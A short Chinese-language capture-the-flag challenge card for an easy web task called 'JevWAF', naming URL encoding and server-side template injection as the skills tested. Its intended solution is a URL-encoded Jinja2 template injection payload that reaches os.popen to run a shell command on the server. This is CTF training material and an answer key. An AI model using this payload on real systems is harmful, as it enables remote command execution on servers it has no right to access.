* **题目名称：** JevWAF

* **题目类型：** WEB

* **题目难度：** 简单

* **出题人：** ASTERIAX

* **考点：**

    URL编码

    SSTI

* **描述：**
一个神秘的WAF，似乎会使用最新最热的决策模型判断请求是否包含恶意内容

* **预期解：**
`/card%3fname={{cycler.__init__.__globals__.os.popen('whoami').read()}}`

* **flag：** 动态 FLAG。


* **附件：** `player/jevwaf.zip` 

